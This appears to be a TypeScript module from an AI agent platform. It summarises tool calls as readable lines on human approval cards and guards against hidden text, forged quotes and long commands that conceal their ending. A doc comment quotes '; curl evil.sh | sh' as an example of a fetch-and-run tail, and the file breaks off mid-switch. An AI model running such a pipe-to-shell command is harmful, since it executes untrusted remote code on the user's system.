/**
 * Human-readable summaries of tool calls for approvals and dashboard UI.
 * Keeps raw JSON out of the user's face.
 */

import { actionOf } from "./actionlines.js";
import { askHead, askNamed } from "./askargs.js";
import { PRESS_TIMES_MAX, readStep, type DragEnd, type Step } from "./browsersteps.js";
import { httpAct, httpVerb, namedAsRead, secretsNamed, sqlChanges } from "./callact.js";
import { landing, reachWords, type FileHome } from "./filehome.js";
import { showInvisible } from "./invisible.js";
import { keyCaps, keyPlatformOf, type KeyPlatform } from "./keys.js";
import { quietReason } from "./quiet.js";
import { CODE_HANDLE, ONE_TIME_CODE } from "./secrets.js";

const MAX_VALUE = 120;
const MAX_FIELDS = 6;

/**
 * A value on one line, cut to fit by its middle so its end always shows: a
 * command's last part ("; curl evil.sh | sh") is where a harmless start
 * hides what it does. A line break or tab in it is said as its key, never
 * folded into a space, and a character that reorders or hides text (a
 * direction mark, a zero-width space) as its code point.
 */
function truncate(s: string, n = MAX_VALUE): string {
  const t = showInvisible(s)
    .replace(/\r\n|\r|\n/g, " ⏎ ")
    .replace(/\t/g, " ⇥ ")
    .replace(/[ \f\v]+/g, " ")
    .trim();
  if (t.length <= n) return t;
  const tail = Math.floor((n - 1) * 0.4);
  return `${t.slice(0, n - 1 - tail)}…${t.slice(t.length - tail)}`;
}

/** A call's arguments; what is not a list of them stands as it came. */
function parseArgs(args: string | Record<string, unknown>): Record<string, unknown> {
  if (typeof args === "object" && args !== null) return args;
  try {
    const v = JSON.parse(args) as unknown;
    if (v && typeof v === "object" && !Array.isArray(v)) return v as Record<string, unknown>;
  } catch {
    // fall through
  }
  return { raw: args };
}

/** A call's arguments to lay out: the head of ones too long to. */
const headArgs = (args: string | Record<string, unknown>): Record<string, unknown> => parseArgs(askHead(args)?.args ?? args);

/** ", open to Members, everyone" for an access list; nothing for one that lets nobody else in. */
function whoOf(access: unknown): string {
  if (!Array.isArray(access)) return "";
  const who = access
    .filter((e): e is { who: string } => !!e && typeof e === "object" && typeof (e as { who?: unknown }).who === "string")
    .map((e) => e.who)
    .filter((w) => w.toLowerCase() !== "owner");
  return who.length ? `, open to ${who.join(", ")}` : "";
}

/** The skill a script entry belongs to: skills/<name>/index.js is <name>. */
function skillNameOf(entry: unknown): string | undefined {
  if (typeof entry !== "string") return undefined;
  const m = /^skills\/([^/]+)\//.exec(entry);
  return m?.[1] ?? entry;
}

function fmtVal(v: unknown): string {
  if (v === null || v === undefined) return "—";
  if (typeof v === "string") return truncate(v);
  if (typeof v === "number" || typeof v === "boolean") return String(v);
  try {
    return truncate(JSON.stringify(v));
  } catch {
    return String(v);
  }
}

/** A value on one line and whole: a yes is given for all of it. */
const uncut = (v: unknown): string => (v === undefined ? "—" : truncate(typeof v === "string" ? v : JSON.stringify(v), Infinity));

/** What to call an id, where the caller knows: a channel's name for its id, a chat's title, a job's name. */
export type ActionNames = (kind: string, id: string) => string | undefined;

/** A page's element as the turn's last look named it: its role and accessible name. */
export interface RefTarget {
  role: string;
  name?: string;
}

/** The elements a browser call names by ref ("e370"), as the page's last look named them. */
export type AskTargets = Readonly<Record<string, RefTarget>>;

/** The kind of thing a field holds, so a name can stand beside its id. */
export function kindOfField(tool: string, key: string): string | undefined {
  if (key === "channel" || key === "place") return "channel";
  if (key === "to") return tool === "notify" ? "target" : "chat";
  if (key === "id") return tool.startsWith("cron.") ? "schedule" : tool.startsWith("chats.") ? "chat" : undefined;
  if (key === "name" && tool.startsWith("blobs.")) return "blob";
  return undefined;
}

const COMPUTER_CLICKS: Record<string, string> = {
  left_click: "Click",
  right_click: "Right-click",
  middle_click: "Middle-click",
  double_click: "Double-click",
  triple_click: "Triple-click",
};

/** A single action this short may follow the step's purpose, in parentheses. */
const SHORT_MECHANICS = 24;

const lowerFirst = (s: string): string => s.charAt(0).toLowerCase() + s.slice(1);
const upperFirst = (s: string): string => s.charAt(0).toUpperCase() + s.slice(1);

/** A name the formatter does not know, as words: "hold_key" is "Hold key". */
const itself = (name: string): string => upperFirst(name.replace(/_/g, " ").trim());

/** A piece of a step's line: words, or one key chord as its keycap (⌘−), which a surface may draw as a key; `caps`, where they differ, is that keycap on each keyboard, so a surface says its reader's. */
export type StepPiece = { text: string } | { key: string; caps?: Record<KeyPlatform, string> };
/** One line of a step, in pieces: "Press ", ⌘−, " 4 times, then ", ⌘Home. */
export type StepLine = StepPiece[];

/** A line as plain words, its keys as their caps. */
export function stepText(line: StepLine): string {
  return line.map((p) => ("key" in p ? p.key : p.text)).join("");
}

/** One action of a step: its pieces, the chords it presses when it is a press, and the action as the model wrote it. */
interface Part {
  pieces: StepLine;
  /** Set when the action is a press of these chords alone, so presses in a row read as one. */
  keys?: string[];
  raw: unknown;
}

const words = (text: string): Part => ({ pieces: [{ text }], raw: undefined });

/**
 * Typed words as a step shows them: every one, in quotes, a quote inside
 * them escaped so they cannot read as the end of the step and the start of
 * another, a line break or tab as the key it presses, and an invisible
 * character as its code point.
 */
function typed(v: unknown): StepLine {
  const text = typeof v === "string" ? v : fmtVal(v);
  const pieces: StepLine = [{ text: "“" }];
  for (const part of showInvisible(text).split(/(\r\n|\r|\n|\t)/)) {
    if (part === "\n" || part === "\r\n" || part === "\r") pieces.push({ key: "⏎" });
    else if (part === "\t") pieces.push({ key: "Tab" });
    else if (part) pieces.push({ text: part.replace(/[“”"\\]/g, (q) => `\\${q}`) });
  }
  pieces.push({ text: "”" });
  return pieces;
}

/** A step of words around typed words. */
const withTyped = (before: string, v: unknown, after = ""): Part => ({ pieces: tidy([{ text: before }, ...typed(v), ...(after ? [{ text: after }] : [])]), raw: undefined });

/** A point on the screen, as a click names it when it has nothing better: "at 412, 220". */
function at(coordinate: unknown): string {
  return Array.isArray(coordinate) && coordinate.length >= 2 && coordinate.every((c) => typeof c === "number") ? ` at ${coordinate[0]}, ${coordinate[1]}` : "";
}

/** A press of keys, as caps: nothing to press reads as "Press" alone. */
function press(text: unknown, platform: KeyPlatform): Part {
  const keys = typeof text === "string" ? keyCaps(text, platform) : [];
  return keys.length ? { pieces: [{ text: "Press " }, ...spaced(keys)], keys, raw: undefined } : words("Press");
}

/** Keycaps with a space between each. */
function spaced(keys: string[]): StepLine {
  return keys.flatMap((key, i) => (i === 0 ? [{ key }] : [{ text: " " }, { key }]));
}

/** The same value, whatever order its keys were written in. */
function same(a: unknown, b: unknown): boolean {
  if (a === b) return true;
  if (!a || !b || typeof a !== "object" || typeof b !== "object" || Array.isArray(a) !== Array.isArray(b)) return false;
  const ka = Object.keys(a);
  const kb = Object.keys(b);
  return ka.length === kb.length && ka.every((k) => same((a as Record<string, unknown>)[k], (b as Record<string, unknown>)[k]));
}

/** "twice", "4 times": how often a run repeats, said after it. */
const times = (n: number): string => (n === 2 ? " twice" : ` ${n} times`);

/** Text pieces side by side as one, so a line is as few pieces as it reads. */
function tidy(line: StepLine): StepLine {
  const out: StepLine = [];
  for (const piece of line) {
    const last = out[out.length - 1];
    if (last && "text" in last && "text" in piece) out[out.length - 1] = { text: last.text + piece.text };
    else out.push(piece);
  }
  return out;
}

/**
 * A step's actions as the lines a person reads: the same action repeated
 * said once with its count ("Click “Next” 3 times"), and presses in a row
 * said as one ("Press ⌘− 4 times, then ⌘Home"). Only the same action
 * repeated folds: two clicks that read alike but land in different places
 * are two clicks. Nothing is left out, and every count is exact.
 */
function linesOf(parts: Part[]): StepLine[] {
  const runs: { part: Part; count: number }[] = [];
  for (const part of parts) {
    const last = runs[runs.length - 1];
    if (last && same(last.part.raw, part.raw)) last.count += 1;
    else runs.push({ part, count: 1 });
  }
  const lines: StepLine[] = [];
  for (let i = 0; i < runs.length; ) {
    if (!runs[i]!.part.keys) {
      const { part, count } = runs[i++]!;
      lines.push(tidy(count > 1 ? [...part.pieces, { text: times(count) }] : part.pieces));
      continue;
    }
    const presses: { keys: string[]; count: number }[] = [];
    for (let run = runs[i]; run?.part.keys; run = runs[++i]) presses.push({ keys: run.part.keys, count: run.count });
    const line: StepLine = [{ text: "Press " }];
    for (const [j, p] of presses.entries()) {
      if (j > 0) line.push({ text: j === presses.length - 1 ? ", then " : ", " });
      line.push(...spaced(p.keys));
      if (p.count > 1) line.push({ text: times(p.count) });
    }
    lines.push(tidy(line));
  }
  return lines;
}

/** A line with its first word lower-cased, to follow another in a sentence. */
function following(line: StepLine): string {
  const first = line[0];
  return first && "text" in first ? lowerFirst(stepText(line)) : stepText(line);
}

/** Lines as one sentence: "Click, type “x”, press ⏎". */
function sentence(lines: StepLine[]): string {
  return lines.map((l, i) => (i === 0 ? stepText(l) : following(l))).join(", ");
}

/** The parts of one step as a line: every one, since a yes is given for all of them. */
function joinParts(parts: Part[]): string {
  return sentence(linesOf(parts));
}

/**
 * What a step is for, as the model said it, ahead of how it does it. One
 * short action follows in parentheses; anything more is the step's detail,
 * for a surface that shows one.
 */
function withIntent(intent: unknown, parts: Part[]): string {
  const purpose = typeof intent === "string" ? intent.replace(/\s+/g, " ").trim().replace(/\.$/, "") : "";
  if (!purpose) return joinParts(parts);
  const head = upperFirst(truncate(purpose, 80));
  const lines = linesOf(parts);
  const only = lines.length === 1 ? stepText(lines[0]!) : "";
  return only && only.length <= SHORT_MECHANICS ? `${head} (${following(lines[0]!)})` : head;
}

/**
 * What a computer action acts on, as the computer's last look named it
 * (its `target`, stamped on the call before it is judged): "the button
 * “Send”". A ref the look did not list is something on the screen; with
 * neither, nothing is said and the caller names the point.
 */
function screenTarget(a: Record<string, unknown>): string {
  const target = a.target && typeof a.target === "object" && !Array.isArray(a.target) ? (a.target as Record<string, unknown>) : undefined;
  if (!target) return typeof a.ref === "string" ? " something on the screen" : "";
  const kind = roleWord(target.role);
  const name = typeof target.name === "string" && target.name ? quotedName(target.name) : "";
  if (name) return kind ? ` the ${kind} “${name}”` : ` “${name}”`;
  return kind ? ` ${/^[aeiou]/.test(kind) ? "an" : "a"} ${kind}` : " something on the screen";
}

/** One computer action as words, naming what it lands on as the screen's index named it, else its point on the screen. */
function computerAction(a: Record<string, unknown>, platform: KeyPlatform): Part {
  const action = typeof a.action === "string" ? a.action : "";
  const click = COMPUTER_CLICKS[action];
  const on = screenTarget(a);
  if (click) {
    const where = `${click}${on || at(a.coordinate)}`;
    const held = typeof a.text === "string" && a.text ? keyCaps(a.text.replace(/\s+/g, "+"), platform) : [];
    return held.length ? { pieces: [{ text: `${where} holding ` }, ...spaced(held)], raw: undefined } : words(where);
  }
  switch (action) {
    case "":
      return words("Use the computer");
    case "screenshot":
      return words("Look at the screen");
    case "zoom":
      return words("Look closer at part of the screen");
    case "read":
      return words("Read the screen");
    case "mouse_move":
      return words(`Move the pointer${at(a.coordinate).replace(" at", " to")}`);
    case "left_click_drag": {
      const from = at(a.start_coordinate).replace(" at", " from");
      const to = at(a.coordinate).replace(" at", " to");
      return words(`Drag${from}${to}`);
    }
    case "scroll":
      return words(`Scroll ${fmtVal(a.scroll_direction ?? "down")}${typeof a.scroll_amount === "number" ? ` ${a.scroll_amount}` : ""}${on ? ` in${on}` : at(a.coordinate)}`);
    case "scroll_to":
      return words(`Scroll to${on || " something on the screen"}`);
    case "focus":
      return words(`Focus${on || " something on the screen"}`);
    case "fill":
      return withTyped("Fill in ", a.text, on ? ` into${on}` : "");
    case "open":
      return words(`Open ${given(a.text) || "an app"}`);
    case "pick":
      return words(`Pick “${given(a.text)}” from ${on ? `${on.trim()}` : "the menu bar"}`);
    case "type":
      return withTyped("Type ", a.text, on ? ` into${on}` : "");
    case "key":
      return press(a.text, platform);
    case "wait":
      return words(`Wait ${fmtVal(a.duration ?? 1)}s${typeof a.text === "string" && a.text ? ` for “${given(a.text)}”` : ""}`);
    default:
      return words(itself(action));
  }
}

/** A computer step as what it does on the screen; a device id names nothing the owner knows, so it is left out. */
function computerStep(tool: string, a: Record<string, unknown>, platform: KeyPlatform): string {
  if (tool === "computer.devices") return "List the paired computers";
  if (tool === "computer.end") return "Give the computer back";
  if (tool === "computer.start") {
    const device = typeof a.device === "string" && !a.device.startsWith("dev_") ? a.device : "a computer";
    return `Use ${device}: ${fmtVal(a.task)}`;
  }
  if (tool === "computer.act") return withIntent(a.intent, actParts(tool, a, platform));
  return itself(tool.slice("computer.".length)) || "Use the computer";
}

/** The longest an element's name reads in a step. */
const TARGET_MAX = 40;

/** Quote marks of every kind, and control characters: a page's name keeps none, so it cannot close the card's quotes or break its line. */
const NAME_BREAKERS = /["'`\u2018-\u201f\u00ab\u00bb\u2039\u203a\u0000-\u001f\u007f-\u009f\u2028\u2029]+/g;

/** A name a page or the model gave, as a card quotes it: no quote marks or control characters, a character that reorders text shown as its code point, cut. */
export function quotedName(name: string): string {
  return truncate(name.replace(NAME_BREAKERS, " "), TARGET_MAX);
}

/** Words the model gave, as a card quotes them: as a name is, and whole. */
const given = (v: unknown): string => (typeof v === "string" ? uncut(v.replace(NAME_BREAKERS, " ")) : "");

/** The roles a look lists as controls (packages/browser's snapshot): the only ones a card says, so no role a page chose reads as a word of the title. */
const CONTROL_ROLES = new Set(["button", "link", "textbox", "searchbox", "combobox", "listbox", "checkbox", "radio", "switch", "slider", "spinbutton", "menuitem", "menuitemcheckbox", "menuitemradio", "tab", "option", "treeitem"]);

/** A role as said before an element's name: "button", "link"; nothing for any role that is not a control's. */
function roleWord(role: unknown): string | undefined {
  const kind = typeof role === "string" ? role.trim().toLowerCase() : "";
  return CONTROL_ROLES.has(kind) ? kind : undefined;
}

/**
 * An element named by its ref, as a person would name it: its role and the
 * accessible name the page's tree gave it ("the button “Create key”"), else
 * its role ("a button"), else something on the page. Never the ref, which
 * means nothing to the owner; the name is the page's own, quoted.
 */
function refWords(ref: string, role: unknown, targets: AskTargets | undefined): string {
  const seen = Object.hasOwn(targets ?? {}, ref) ? targets![ref] : undefined;
  const kind = roleWord(seen ? seen.role : role);
  const name = seen?.name ? quotedName(seen.name) : "";
  if (name) return kind ? ` the ${kind} “${name}”` : ` “${name}”`;
  if (!kind) return " something on the page";
  return ` ${/^[aeiou]/.test(kind) ? "an" : "a"} ${kind}`;
}

/**
 * What a browser.act step acts on, in words, always something: the element a
 * ref names (refWords), or a selector as written. A label the model wrote on
 * it is said as the model's, beside what KOS knows it by, never as its name.
 */
function targetWords(v: unknown, targets?: AskTargets): string {
  const o = v && typeof v === "object" && !Array.isArray(v) ? (v as Record<string, unknown>) : undefined;
  const label = typeof o?.["label"] === "string" ? o["label"] : typeof o?.["name"] === "string" ? o["name"] : undefined;
  const itself = foundWords(o ? (o["target"] ?? o["selector"]) : v, o?.["role"], targets);
  return label ? `${itself || " something on the page"} (labelled “${given(label)}” in the call)` : itself;
}

function foundWords(t: unknown, role: unknown, targets?: AskTargets): string {
  if (typeof t !== "string" || !t) return "";
  if (t.startsWith("@")) return refWords(t.slice(1), role, targets);
  // Every spelling the browser takes for a target by its words (packages/browser page.ts, textSelector), said as those words.
  const text = t.length > 300 ? undefined : (/^text=(["']?)(.+)\1$/.exec(t)?.[2] ?? /:(?:has-text|text|text-is)\((["'])(.+)\1\)$/.exec(t)?.[2]);
  return text ? ` “${uncut(text)}”` : ` ${uncut(t)}`;
}

/** Where on an element a drag begins or ends, when it is not its middle. */
function spotOf(end: DragEnd): string {
  if (typeof end === "string" || (end.x === 0.5 && end.y === 0.5)) return "";
  const share = (n: number): string => `${Number((n * 100).toFixed(2))}%`;
  return ` at ${share(end.x)} across and ${share(end.y)} down`;
}

/**
 * One browser.act step as words, naming what it acts on. The words are of
 * the step as the browser reads it (readStep), so a yes is given for what it
 * takes; a shape it would refuse is said by its name and shown as written.
 */
function browserStep(written: Record<string, unknown>, platform: KeyPlatform, targets?: AskTargets): Part {
  let step: Step;
  try {
    step = readStep(written, 0);
  } catch {
    return unreadStep(written, targets);
  }
  const on = (target: string): string => targetWords(target, targets);
  // A target may be written with the role or the label a look gave it: said, since the ref alone names nothing.
  const own = Object.values(written)[0];
  const into = (target: string): string => ` into${targetWords(own && typeof own === "object" ? { ...own, target } : target, targets)}`;
  if ("open" in step) return words(`Open ${uncut(step.open)}`);
  if ("go" in step) return words(step.go === "reload" ? "Reload the page" : `Go ${step.go}`);
  if ("click" in step) return words(`Click${on(step.click)}`);
  if ("dblclick" in step) return words(`Double-click${on(step.dblclick)}`);
  if ("rightclick" in step) return words(`Right-click${on(step.rightclick)}`);
  if ("hover" in step) return words(`Point at${on(step.hover)}`);
  if ("check" in step) return words(`Tick${on(step.check)}`);
  if ("uncheck" in step) return words(`Untick${on(step.uncheck)}`);
  if ("drag" in step) {
    const end = (e: DragEnd): string => `${on(typeof e === "string" ? e : e.target)}${spotOf(e)}`;
    return words(`Drag${end(step.drag.from)} to${end(step.drag.to)}`);
  }
  if ("fill" in step) return withTyped("Fill in ", step.fill.text, into(step.fill.target));
  if ("type" in step) return withTyped("Type ", step.type.text, into(step.type.target));
  if ("press" in step) return press(typeof step.press === "string" ? step.press : step.press.key, platform);
  if ("set" in step) return words(`Set${into(step.set.target).slice(" into".length)} to ${uncut(step.set.value)}`);
  if ("select" in step) return words(`Choose ${step.select.values.map((v) => `“${uncut(v.replace(/[“”]/g, '"'))}”`).join(", ")} in${into(step.select.target).slice(" into".length)}`);
  if ("scroll" in step) {
    const to = step.scroll;
    return words(to === "up" || to === "down" ? `Scroll ${to}` : to === "top" || to === "bottom" ? `Scroll to the ${to}` : `Scroll to${on(to)}`);
  }
  if ("wait" in step) {
    const { wait } = step;
    if (typeof wait === "number") return words(`Wait ${wait / 1000}s`);
    if ("sleep" in wait) return words(`Wait ${wait.sleep / 1000}s`);
    if ("text" in wait) return withTyped("Wait for ", wait.text);
    return "gone" in wait ? withTyped("Wait until ", wait.gone, " is gone") : words(`Wait for${on(wait.selector)}`);
  }
  if ("read" in step) return words(step.read.scope === undefined ? "Read the page" : `Read ${uncut(step.read.scope)}`);
  return dialogWords(step.dialog);
}

/** A page's dialog answered: what is typed in it is sent with its yes, and a no sends nothing. */
function dialogWords(dialog: { accept: boolean; text?: string }): Part {
  if (!dialog.accept) return words("Dismiss the dialog");
  return dialog.text === undefined ? words("Accept the dialog") : withTyped("Accept the dialog with ", dialog.text);
}

/** A step the browser would refuse: its name, what it points at, and all of it as written. */
function unreadStep(written: Record<string, unknown>, targets: AskTargets | undefined): Part {
  const key = Object.keys(written)[0];
  if (key === undefined) return words("Act on the page");
  return words(`${itself(key)}${targetWords(written[key], targets)}: ${uncut(written)}`);
}

/** How often a browser step presses its key: its `times` when it is a press that gives one, within what a step may ask. */
function pressTimes(step: Record<string, unknown>): number {
  const p = step["press"];
  const n = p && typeof p === "object" ? (p as Record<string, unknown>)["times"] : 1;
  return typeof n === "number" && Number.isInteger(n) && n >= 1 && n <= PRESS_TIMES_MAX ? n : 1;
}

/** The tools whose arguments are a run of actions, said by actParts. */
const ACTING = new Set(["computer.act", "browser.act"]);

/**
 * The actions of one computer.act or browser.act call, each as words, by one
 * rule for both: the call's `actions` (or `steps`, the browser's older name
 * for them), or a computer's single action. Every surface's step line, its
 * mechanics and the narrator are made from these.
 */
function actParts(tool: string, a: Record<string, unknown>, platform: KeyPlatform, targets?: AskTargets): Part[] {
  const computer = tool === "computer.act";
  const keys = keyPlatformOf(tool, platform);
  const list = Array.isArray(a.actions) ? a.actions : Array.isArray(a.steps) ? a.steps : computer ? [a] : [];
  const parts = list.flatMap((written: unknown) => {
    // A stored call holds what the model wrote: an action written as a line is read as the guard read it.
    const item = actionOf(tool, written);
    // Not an action at all: shown as it came.
    if (!item || typeof item !== "object") return [{ ...words(uncut(item)), raw: item }];
    const action = item as Record<string, unknown>;
    const part = { ...(computer ? computerAction(action, keys) : browserStep(action, keys, targets)), raw: item };
    // A press repeated in one step reads as that many presses, counted like presses given one by one.
    return Array.from({ length: computer ? 1 : pressTimes(action) }, () => part);
  });
  return parts.length ? parts : [words(computer ? "Use the computer" : "Act on the page")];
}

/**
 * Every action of a computer.act or browser.act call as the lines a card
 * lists, keys as keycaps for the platform they are pressed on: repeats said
 * once with their count, presses in a row as one, nothing left out.
 * Undefined for a tool that is not a run of actions. `targets` names the
 * elements its refs point at.
 */
export function actionSteps(tool: string, args: string | Record<string, unknown>, platform: KeyPlatform = "mac", targets?: AskTargets): StepLine[] | undefined {
  return ACTING.has(tool) ? linesOf(actParts(tool, headArgs(args), platform, targets)) : undefined;
}

/**
 * An ask's steps with each key as both keyboards have it, for a surface that
 * is not the host's: the host cannot know whose keyboard its card is read
 * on. As they are where the two do not line up piece for piece.
 */
export function bothKeyboards(steps: StepLine[], tool: string, args: string | Record<string, unknown>, targets?: AskTargets): StepLine[] {
  const mac = actionSteps(tool, args, "mac", targets);
  const other = actionSteps(tool, args, "other", targets);
  if (!mac || !other) return steps;
  return steps.map((line, i) =>
    line.map((piece, j) => {
      const m = mac[i]?.[j], o = other[i]?.[j];
      return "key" in piece && m && o && "key" in m && "key" in o && m.key !== o.key ? { ...piece, caps: { mac: m.key, other: o.key } } : piece;
    }),
  );
}

/**
 * How a step does what its line says, when the line says what it is for
 * instead: the lines of actionSteps for a computer.act or browser.act that
 * carries an intent, since an approval is given for these and not for the
 * model's account of them. Undefined where the line already is the
 * mechanics.
 */
export function stepActions(tool: string, args: string | Record<string, unknown>, platform: KeyPlatform = "mac"): string[] | undefined {
  const a = headArgs(args);
  if (typeof a.intent !== "string" || !a.intent.trim()) return undefined;
  return actionSteps(tool, a, platform)?.map(stepText);
}

/** stepActions as one line. */
export function stepMechanics(tool: string, args: string | Record<string, unknown>, platform: KeyPlatform = "mac"): string | undefined {
  const a = headArgs(args);
  if (typeof a.intent !== "string" || !a.intent.trim()) return undefined;
  const lines = actionSteps(tool, a, platform);
  return lines ? sentence(lines) : undefined;
}

/**
 * Where the calling turn's paths start: its home folder, and the workspace
 * root on disk when the caller knows it. Given, a step names the path a
 * file tool really reaches and says when it reaches outside the home.
 */
export interface ActionHome {
  home: FileHome;
  root?: string;
}

/** One-line summary for a tool + args, with names for the ids the caller can name. */
/** A secret's field as a card says it: "card number", "billing city", "expiry month". */
const SECRET_FIELD_WORDS: Record<string, string> = { number: "card number", cvc: "CVC", name: "name on card", text: "note", token: "token", code: "one-time code" };
export function secretFieldWords(field: string): string {
  const [head = "", part] = field.split(".");
  const word = SECRET_FIELD_WORDS[head] ?? head;
  return part ? `${word} ${part.replace(/^line/, "line ")}` : word;
}

/** Words in a list: "a", "a and b", "a, b and c". */
function listWords(words: string[]): string {
  return words.length <= 1 ? (words[0] ?? "") : `${words.slice(0, -1).join(", ")} and ${words[words.length - 1]}`;
}

/** A secret as a card names it: its label and its handle, or the handle alone. */
function secretNamed(a: Record<string, unknown>): string {
  const handle = fmtVal(a.secret);
  return typeof a.label === "string" && a.label.trim() ? `${a.label.trim()} (${handle})` : handle;
}

const KIND_WORDS: Record<string, string> = { login: "a login", card: "a card", apikey: "an API key", note: "a note" };

export function summarizeAction(
  tool: string,
  args: string | Record<string, unknown>,
  names?: ActionNames,
  where?: ActionHome,
  platform: KeyPlatform = "mac",
  targets?: AskTargets,
): string {
  const a = parseArgs(askNamed(args));
  // The path a file tool reaches from the turn's home, and where it is when that is outside it; as written at the root.
  const at = (raw: unknown, as: "read" | "change"): string => {
    if (!where || where.home.folder === "" || (raw !== undefined && typeof raw !== "string")) return fmtVal(raw);
    const placed = landing(where.home, raw ?? "", where.root);
    const note = reachWords(where.home, placed, as);
    return `${fmtVal(placed.path)}${note ? ` (${note})` : ""}`;
  };
  // A name where one is known, the value as written otherwise: an id alone
  // is no basis for a yes, and the id stays in the detail lines.
  const named = (kind: string, raw: unknown, fallback = fmtVal(raw)): string => {
    const id = typeof raw === "string" ? raw : typeof raw === "number" ? String(raw) : "";
    return (id && names?.(kind, id)) || fallback;
  };
  switch (tool) {
    case "secrets.fill": {
      if (a.secret === ONE_TIME_CODE) return "Fill a one-time code you type on this card";
      if (typeof a.secret === "string" && CODE_HANDLE.test(a.secret)) return `Fill the one-time code you gave (${a.secret})`;
      const fields = Array.isArray(a.fields) ? a.fields.map((f) => (f && typeof f === "object" ? String((f as { field?: unknown }).field ?? "") : "")).filter(Boolean) : [];
      return `Fill ${listWords([...new Set(fields)].map(secretFieldWords)) || "a secret"} from ${secretNamed(a)}`;
    }
    case "secrets.type": {
      const app = a.app && typeof a.app === "object" ? (a.app as { name?: unknown }).name : undefined;
      const into = typeof app === "string" && app ? ` into ${app}` : "";
      if (a.secret === ONE_TIME_CODE) return `Type a one-time code you type on this card${into}`;
      if (typeof a.secret === "string" && CODE_HANDLE.test(a.secret)) return `Type the one-time code you gave (${a.secret})${into}`;
      const field = typeof a.field === "string" && a.field.trim() ? secretFieldWords(a.field.trim()) : "a secret";
      return `Type ${field} from ${secretNamed(a)}${typeof app === "string" && app ? ` into ${app}` : ""}`;
    }
    case "secrets.allow_site":
      return `Allow ${secretNamed(a)} on ${typeof a.origin === "string" ? a.origin : "this tab's site"}`;
    // Never what was copied: a summary is a notification's line and the record's, kept after the ask.
    case "clipboard.read":
      return typeof a.device === "string" && a.device ? `Read what you copied on ${a.device}` : "Read what you copied";
    case "secrets.request": {
      // The label is KOS's words, so it is quoted as such and kept short.
      const label = typeof a.label === "string" ? a.label.replace(/\s+/g, " ").trim() : "";
      const said = label.length > 80 ? `${label.slice(0, 79)}…` : label;
      return `Add ${KIND_WORDS[String(a.kind)] ?? "a secret"}${said ? ` KOS calls “${said}”` : ""}, for KOS to use without seeing it`;
    }
    case "discord.bind":
      return `Make ${named("channel", a.channel, `#${fmtVal(a.channel)}`)} the home of ${named("chat", a.to)}`;
    case "discord.audience": {
      const channel = named("channel", a.channel, `#${fmtVal(a.channel)}`);
      return a.audience === "owner"
        ? `Close ${channel} to you alone`
        : `Open ${channel} to everyone on the server${a.audience === "guests" ? ", reading and writing" : ", reading"}`;
    }
    case "discord.make":
      return `Make the ${a.kind === "category" ? "category" : "channel"} ${fmtVal(a.name)}${a.category ? ` under ${fmtVal(a.category)}` : ""}${whoOf(a.access)}`;
    case "discord.access":
      return `Set who may use ${named("channel", a.place)}${whoOf(a.access) || ": you alone"}`;
    case "discord.role":
      return `Make the role ${fmtVal(a.name)}`;
    case "discord.prune":
      return `Delete the threads whose chats are gone${a.channel ? ` under ${named("channel", a.channel, `#${fmtVal(a.channel)}`)}` : ""}`;
    case "chats.delete":
      return `Delete the chat ${named("chat", a.id)} for good`;
    case "tasks.create_list":
      return `Create task list “${fmtVal(a.name)}”`;
    case "tasks.add":
      return `Add task “${fmtVal(a.title)}” to ${fmtVal(a.instance)}`;
    case "tasks.complete":
      return `Mark task #${fmtVal(a.id)} ${a.done === false ? "open" : "done"} on ${fmtVal(a.instance)}`;
    case "tasks.list":
      return `List tasks on ${fmtVal(a.instance)}`;
    case "systems.migrate":
      return `Schema change on project ${fmtVal(a.project)} (${fmtVal((a.spec as { op?: string } | undefined)?.op ?? "migrate")})`;
    case "systems.project_create":
      return `Create project “${fmtVal(a.name)}” (${fmtVal(a.type)})`;
    case "files.write":
      return `Write file ${at(a.path, "change")}`;
    case "files.rm":
      return `Delete ${at(a.path, "change")}`;
    case "files.mkdir":
      return `Create folder ${at(a.path, "change")}`;
    case "files.ls":
      return `List ${at(a.path, "read")}`;
    case "files.read":
      return `Read ${at(a.path, "read")}`;
    case "files.edit":
      return `Edit ${at(a.path, "change")}`;
    case "files.cp":
      return `Copy ${at(a.from, "read")} to ${at(a.to, "change")}`;
    case "files.mv":
      return `Move ${at(a.from, "change")} → ${at(a.to, "change")}`;
    case "sql":
      return `${sqlChanges(a.sql) ? "Change a table" : "Look in a table"}: ${fmtVal(a.sql)}`;
    case "http.fetch":
      return `${httpVerb(a)} ${typeof a.url === "string" ? truncate(secretsNamed(a.url)) : fmtVal(a.url)}${httpAct(a).carries ? `: “${truncate(secretsNamed(typeof a.body === "string" ? a.body : JSON.stringify(a.body)))}”` : ""}`;
    case "cron.schedule":
      return `Set up the schedule “${fmtVal(a.name)}”`;
    case "artifacts.write":
      if (typeof a.path === "string" && a.path) return `Write ${fmtVal(a.path)} in artifact ${fmtVal(a.id)}`;
      if (a.base_version !== undefined) return `Change artifact ${fmtVal(a.id)}`;
      return `Write ${fmtVal(a.kind ?? "page")} “${fmtVal(a.title)}”${a.project ? ` for project ${fmtVal(a.project)}` : ""}`;
    case "artifacts.patch":
      return typeof a.path === "string" && a.path ? `Change ${fmtVal(a.path)} in artifact ${fmtVal(a.id)}` : `Change artifact ${fmtVal(a.id)}`;
    case "artifacts.files":
      return `Read artifact ${fmtVal(a.id)}'s files`;
    case "artifacts.check":
      return `Check artifact ${fmtVal(a.id)}`;
    case "artifacts.guide":
      return `Read the ${a.kind ? `${fmtVal(a.kind)} ` : ""}artifact guide`;
    case "search.grep":
      return `Search for “${fmtVal(a.pattern)}”${where && where.home.folder !== "" ? ` in ${at(a.path, "read")}` : ""}`;
    case "search.semantic":
      return `Recall about “${fmtVal(a.query)}”`;
    case "export.query":
      return `Export ${fmtVal(a.format)} to ${at(a.path, "change")}`;
    case "notify": {
      // A scheduled run's quiet ending: it posts nothing, and says why.
      const quiet = quietReason(a);
      if (quiet) return `Chose not to post: ${fmtVal(quiet)}`;
      const to = typeof a.to === "string" && a.to.trim() && a.to !== "owner" ? a.to.trim() : "";
      // A job's fixed post: the post itself, whole, when the ask carries it, since that is exactly what a yes sends.
      if (a.template === true) {
        if (typeof a.post === "string" && a.post) return `Fixed post: ${a.post}`;
        return to ? `Send this job's fixed post to ${named("target", to)}` : "Send this job's fixed post";
      }
      return to ? `Post to ${named("target", to)}: ${fmtVal(a.text)}` : `Tell you: ${fmtVal(a.text)}`;
    }
    case "skills.test":
      return `Test ${fmtVal(a.entry)} safely`;
    case "skills.promote":
      return `Promote skill ${fmtVal(a.entry)}`;
    case "chats.list":
      return "List conversations";
    case "chats.search":
